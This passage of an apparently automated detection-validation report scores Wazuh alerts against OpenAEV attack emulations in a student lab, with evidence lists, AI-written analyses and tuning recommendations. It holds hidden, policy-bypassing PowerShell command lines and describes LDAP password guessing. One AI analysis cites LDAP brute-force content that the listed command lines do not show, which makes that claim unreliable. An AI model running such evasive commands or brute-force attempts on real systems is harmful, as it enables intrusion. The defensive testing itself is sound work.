  - Behaviors: `brute_force_credential_stuffing, brute_force_password_cracking, brute_force_password_guessing, brute_force_password_spraying`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-e849f50a-935f-4c6c-b7b0-2140214f4f7a\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:16:04.736+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `brute_force_credential_stuffing, brute_force_password_cracking, brute_force_password_guessing, brute_force_password_spraying`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-730f14ae-0b5b-4aba-8362-9261b7659bcb\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:17:11.977+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `brute_force_credential_stuffing, brute_force_password_cracking, brute_force_password_guessing, brute_force_password_spraying`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-cb04dbc5-69cb-4f86-9675-2af0a2fd4c52\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:18:19.914+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `brute_force_credential_stuffing, brute_force_password_cracking, brute_force_password_guessing, brute_force_password_spraying`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ad92f769-9c18-49e1-ac18-8b494ff5728d\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:13:15.881+0000` Rule=`92052` EventID=`1` Match=`summary_match`
  - Behaviors: `brute_force_credential_stuffing, brute_force_password_cracking, brute_force_password_guessing, brute_force_password_spraying`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `\"cmd.exe\" /d /c powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ae0022c7-3772-4318-8040-22e25dacc794\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:14:23.934+0000` Rule=`92052` EventID=`1` Match=`summary_match`
  - Behaviors: `brute_force_credential_stuffing, brute_force_password_cracking, brute_force_password_guessing, brute_force_password_spraying`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `\"cmd.exe\" /d /c powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-dc3f68f0-512e-4336-ad44-b9663b177423\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)

### AI Analysis
Wazuh successfully captured a PowerShell execution (`rule_id 92021`) where the `commandLine` provides extremely specific semantic evidence for `T1110.001` (Brute Force: Password Guessing). The `commandLine` directly shows the use of `System.DirectoryServices.Protocols.LdapConnection`, `System.Net.NetworkCredential`, `Get-Content -Path "passwords.txt"`, and the `bind()` method, which are all indicative of an LDAP brute-force attack against a domain controller. The aggregated `observed_behavior` also correctly identifies `brute_force_password_guessing` and related behaviors. Despite the misleading `rule_description` from Wazuh (`Powershell was used to delete files or directories`), the direct command-line content makes this a strong detection.

### Missing Telemetry
- Explicit MITRE ATT&CK technique T1110.001 tagging from Wazuh.
- A more accurate `rule_description` for `rule_id 92021` that reflects credential brute-forcing via LDAP, rather than 'Powershell was used to delete files or directories'.

### Recommendations
- Correct the `rule_description` for Wazuh `rule_id 92021` to accurately reflect LDAP brute-forcing, as the `commandLine` content is highly specific and matches `T1110.001`.
- Enhance Wazuh rules to explicitly tag `T1110.001` when `System.DirectoryServices.Protocols.LdapConnection` or similar LDAP-related credential brute-forcing patterns are detected in PowerShell command lines.
- Consider integrating Windows Event Log analysis for failed LDAP bind attempts (e.g., security event IDs 4625/4771 on domain controllers) to correlate with brute-force attempts.

---

## T1053.005 - Powershell Cmdlet Scheduled Task
- Technique Name: `Scheduled Task/Job: Scheduled Task`
- Attack Type: `execution`
- Detected: `False`
- Rule Score: `62/100`
- AI Confidence: `0/100`
- Final Score: `62/100`
- Score Breakdown: `{'behavior_score': 0.8, 'artifact_score': 0.333, 'severity_score': 0.4, 'total': 62}`

### Evidence Summary
- Expected behaviors: `kubernetes_cronjob, scheduled_task_job_at, scheduled_task_job_cron, scheduled_task_job_systemd_timers, scheduled_task_persistence`
- Observed behaviors: `scheduled_task_job_at, scheduled_task_job_cron, scheduled_task_job_systemd_timers, scheduled_task_persistence`
- Observed MITRE: `N/A`
- Matched alert count: `69`

### Rule Evidence
- `62/100` Time=`2026-07-15T10:13:16.924+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `scheduled_task_job_at, scheduled_task_job_cron, scheduled_task_job_systemd_timers, scheduled_task_persistence`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ae0022c7-3772-4318-8040-22e25dacc794\\execution.ps1\"`
  - Reason: Behavior match (80%), Artifact match (33%), Severity impact (40%)
- `62/100` Time=`2026-07-15T10:14:23.940+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `scheduled_task_job_at, scheduled_task_job_cron, scheduled_task_job_systemd_timers, scheduled_task_persistence`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-dc3f68f0-512e-4336-ad44-b9663b177423\\execution.ps1\"`
  - Reason: Behavior match (80%), Artifact match (33%), Severity impact (40%)
- `62/100` Time=`2026-07-15T10:15:30.209+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `scheduled_task_job_at, scheduled_task_job_cron, scheduled_task_job_systemd_timers, scheduled_task_persistence`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-e849f50a-935f-4c6c-b7b0-2140214f4f7a\\execution.ps1\"`
  - Reason: Behavior match (80%), Artifact match (33%), Severity impact (40%)
- `62/100` Time=`2026-07-15T10:16:04.736+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `scheduled_task_job_at, scheduled_task_job_cron, scheduled_task_job_systemd_timers, scheduled_task_persistence`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-730f14ae-0b5b-4aba-8362-9261b7659bcb\\execution.ps1\"`
  - Reason: Behavior match (80%), Artifact match (33%), Severity impact (40%)
- `62/100` Time=`2026-07-15T10:17:11.977+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `scheduled_task_job_at, scheduled_task_job_cron, scheduled_task_job_systemd_timers, scheduled_task_persistence`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-cb04dbc5-69cb-4f86-9675-2af0a2fd4c52\\execution.ps1\"`
  - Reason: Behavior match (80%), Artifact match (33%), Severity impact (40%)
- `62/100` Time=`2026-07-15T10:18:19.914+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `scheduled_task_job_at, scheduled_task_job_cron, scheduled_task_job_systemd_timers, scheduled_task_persistence`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ad92f769-9c18-49e1-ac18-8b494ff5728d\\execution.ps1\"`
  - Reason: Behavior match (80%), Artifact match (33%), Severity impact (40%)
- `62/100` Time=`2026-07-15T10:13:15.881+0000` Rule=`92052` EventID=`1` Match=`summary_match`
  - Behaviors: `scheduled_task_job_at, scheduled_task_job_cron, scheduled_task_job_systemd_timers, scheduled_task_persistence`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `\"cmd.exe\" /d /c powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ae0022c7-3772-4318-8040-22e25dacc794\\execution.ps1\"`
  - Reason: Behavior match (80%), Artifact match (33%), Severity impact (40%)
- `62/100` Time=`2026-07-15T10:14:23.934+0000` Rule=`92052` EventID=`1` Match=`summary_match`
  - Behaviors: `scheduled_task_job_at, scheduled_task_job_cron, scheduled_task_job_systemd_timers, scheduled_task_persistence`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `\"cmd.exe\" /d /c powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-dc3f68f0-512e-4336-ad44-b9663b177423\\execution.ps1\"`
  - Reason: Behavior match (80%), Artifact match (33%), Severity impact (40%)

### AI Analysis
Wazuh detected generic PowerShell script execution (`rule_id 92029`), and the aggregated `observed_behavior` correctly mapped this activity to `scheduled_task_persistence`, which directly corresponds to `T1053.005`. The execution process (`powershell.exe`) aligns with the `OpenAEV command` which utilizes PowerShell cmdlets to create the scheduled task. However, Wazuh's direct evidence, the `commandLine` ('-File execution.ps1'), is generic and does not explicitly reveal the `New-ScheduledTaskAction`, `Register-ScheduledTask`, or other scheduled task-related cmdlets. This suggests that while the higher-level behavior was identified (likely through deeper analysis of the script content by OpenAEV), Wazuh's initial alert lacked the granular details to directly confirm the scheduled task creation.

### Missing Telemetry
- Explicit MITRE ATT&CK technique T1053.005 tagging from Wazuh.
- Specific PowerShell command-line arguments or script content detailing the use of `New-ScheduledTaskAction`, `Register-ScheduledTask`, or similar cmdlets for scheduled task creation.
- Windows Event Log ID 4698 (A scheduled task was created) or Sysmon Event ID 1 (Process Create) for `schtasks.exe` with `/create` arguments.

### Recommendations
- Enhance Wazuh's PowerShell logging and parsing to capture `New-ScheduledTask*` and `Register-ScheduledTask` cmdlets when they appear in command lines or script blocks (e.g., by enabling PowerShell script block logging).
- Integrate with Sysmon or monitor Windows Event ID 4698 for direct detection of scheduled task creation, which provides stronger evidence.
- Develop custom Wazuh rules to specifically detect scheduled task creation activities via PowerShell or `schtasks.exe` and map them to `T1053.005`.

---

## T1059.001 - PowerShell Command Execution
- Technique Name: `Command and Scripting Interpreter: PowerShell`
- Attack Type: `execution`
- Detected: `True`
- Rule Score: `74/100`
- AI Confidence: `1/100`
- Final Score: `74/100`
- Score Breakdown: `{'behavior_score': 1.0, 'artifact_score': 0.333, 'severity_score': 0.4, 'total': 74}`

### Evidence Summary
- Expected behaviors: `command_and_scripting_interpreter, command_and_scripting_interpreter_autohotkey_autoit, command_and_scripting_interpreter_bash, command_and_scripting_interpreter_javascript, command_and_scripting_interpreter_python, command_and_scripting_interpreter_visual_basic, powershell_execution, windows_command_shell_execution`
- Observed behaviors: `command_and_scripting_interpreter, command_and_scripting_interpreter_autohotkey_autoit, command_and_scripting_interpreter_bash, command_and_scripting_interpreter_javascript, command_and_scripting_interpreter_python, command_and_scripting_interpreter_visual_basic, powershell_execution, windows_command_shell_execution`
- Observed MITRE: `T1059.001, T1059.003`
- Matched alert count: `69`

### Rule Evidence
- `74/100` Time=`2026-07-15T10:13:16.924+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `command_and_scripting_interpreter, command_and_scripting_interpreter_autohotkey_autoit, command_and_scripting_interpreter_bash, command_and_scripting_interpreter_javascript, command_and_scripting_interpreter_python, command_and_scripting_interpreter_visual_basic, powershell_execution, windows_command_shell_execution`
  - Processes: `cmd.exe, powershell.exe, sh`
  - MITRE: `T1059.001`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ae0022c7-3772-4318-8040-22e25dacc794\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:14:23.940+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `command_and_scripting_interpreter, command_and_scripting_interpreter_autohotkey_autoit, command_and_scripting_interpreter_bash, command_and_scripting_interpreter_javascript, command_and_scripting_interpreter_python, command_and_scripting_interpreter_visual_basic, powershell_execution, windows_command_shell_execution`
  - Processes: `cmd.exe, powershell.exe, sh`
  - MITRE: `T1059.001`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-dc3f68f0-512e-4336-ad44-b9663b177423\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:15:30.209+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `command_and_scripting_interpreter, command_and_scripting_interpreter_autohotkey_autoit, command_and_scripting_interpreter_bash, command_and_scripting_interpreter_javascript, command_and_scripting_interpreter_python, command_and_scripting_interpreter_visual_basic, powershell_execution, windows_command_shell_execution`
  - Processes: `cmd.exe, powershell.exe, sh`
  - MITRE: `T1059.001`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-e849f50a-935f-4c6c-b7b0-2140214f4f7a\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:16:04.736+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `command_and_scripting_interpreter, command_and_scripting_interpreter_autohotkey_autoit, command_and_scripting_interpreter_bash, command_and_scripting_interpreter_javascript, command_and_scripting_interpreter_python, command_and_scripting_interpreter_visual_basic, powershell_execution, windows_command_shell_execution`
  - Processes: `cmd.exe, powershell.exe, sh`
  - MITRE: `T1059.001`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-730f14ae-0b5b-4aba-8362-9261b7659bcb\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:17:11.977+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `command_and_scripting_interpreter, command_and_scripting_interpreter_autohotkey_autoit, command_and_scripting_interpreter_bash, command_and_scripting_interpreter_javascript, command_and_scripting_interpreter_python, command_and_scripting_interpreter_visual_basic, powershell_execution, windows_command_shell_execution`
  - Processes: `cmd.exe, powershell.exe, sh`
  - MITRE: `T1059.001`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-cb04dbc5-69cb-4f86-9675-2af0a2fd4c52\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:18:19.914+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `command_and_scripting_interpreter, command_and_scripting_interpreter_autohotkey_autoit, command_and_scripting_interpreter_bash, command_and_scripting_interpreter_javascript, command_and_scripting_interpreter_python, command_and_scripting_interpreter_visual_basic, powershell_execution, windows_command_shell_execution`
  - Processes: `cmd.exe, powershell.exe, sh`
  - MITRE: `T1059.001`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ad92f769-9c18-49e1-ac18-8b494ff5728d\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:13:15.881+0000` Rule=`92052` EventID=`1` Match=`summary_match`
  - Behaviors: `command_and_scripting_interpreter, command_and_scripting_interpreter_autohotkey_autoit, command_and_scripting_interpreter_bash, command_and_scripting_interpreter_javascript, command_and_scripting_interpreter_python, command_and_scripting_interpreter_visual_basic, powershell_execution, windows_command_shell_execution`
  - Processes: `cmd.exe, powershell.exe, sh`
  - MITRE: `T1059.003`
  - CommandLine: `\"cmd.exe\" /d /c powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ae0022c7-3772-4318-8040-22e25dacc794\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:14:23.934+0000` Rule=`92052` EventID=`1` Match=`summary_match`
  - Behaviors: `command_and_scripting_interpreter, command_and_scripting_interpreter_autohotkey_autoit, command_and_scripting_interpreter_bash, command_and_scripting_interpreter_javascript, command_and_scripting_interpreter_python, command_and_scripting_interpreter_visual_basic, powershell_execution, windows_command_shell_execution`
  - Processes: `cmd.exe, powershell.exe, sh`
  - MITRE: `T1059.003`
  - CommandLine: `\"cmd.exe\" /d /c powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-dc3f68f0-512e-4336-ad44-b9663b177423\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)

### AI Analysis
This is a strong and accurate detection. Wazuh observed `powershell.exe` being executed, with `cmd.exe` as its parent process, and `rule_id 92029` captured this. Crucially, the aggregated `observed_behavior` explicitly tags both `T1059.001` (PowerShell Execution) and `T1059.003` (Windows Command Shell Execution), directly matching the expected MITRE ATT&CK techniques. While the `OpenAEV command` specified an obfuscated inline command (`-e`), the observed `commandLine` executing a script file (`-File execution.ps1`) represents a semantically equivalent form of PowerShell command execution. The combination of observed processes, behaviors, and explicit MITRE tags indicates a high-confidence detection.

### Missing Telemetry
- The specific obfuscated/encoded PowerShell command content if the original `OpenAEV command` (`powershell.exe -e #{obfuscated_code}`) was used, as Wazuh observed script file execution (`-File execution.ps1`) instead.

### Recommendations
- Continue to monitor PowerShell execution, especially when invoked by `cmd.exe`, with robust parsing for different argument types (e.g., `-Command`, `-EncodedCommand`, `-File`).
- Ensure PowerShell script block logging is enabled to capture the content of `execution.ps1` files, which would provide even greater fidelity into the executed commands.
- Maintain and refine existing rules that explicitly map PowerShell execution patterns to `T1059.001` and `T1059.003` to ensure consistent and accurate MITRE ATT&CK tagging.

---

# Final Average Score: 72/100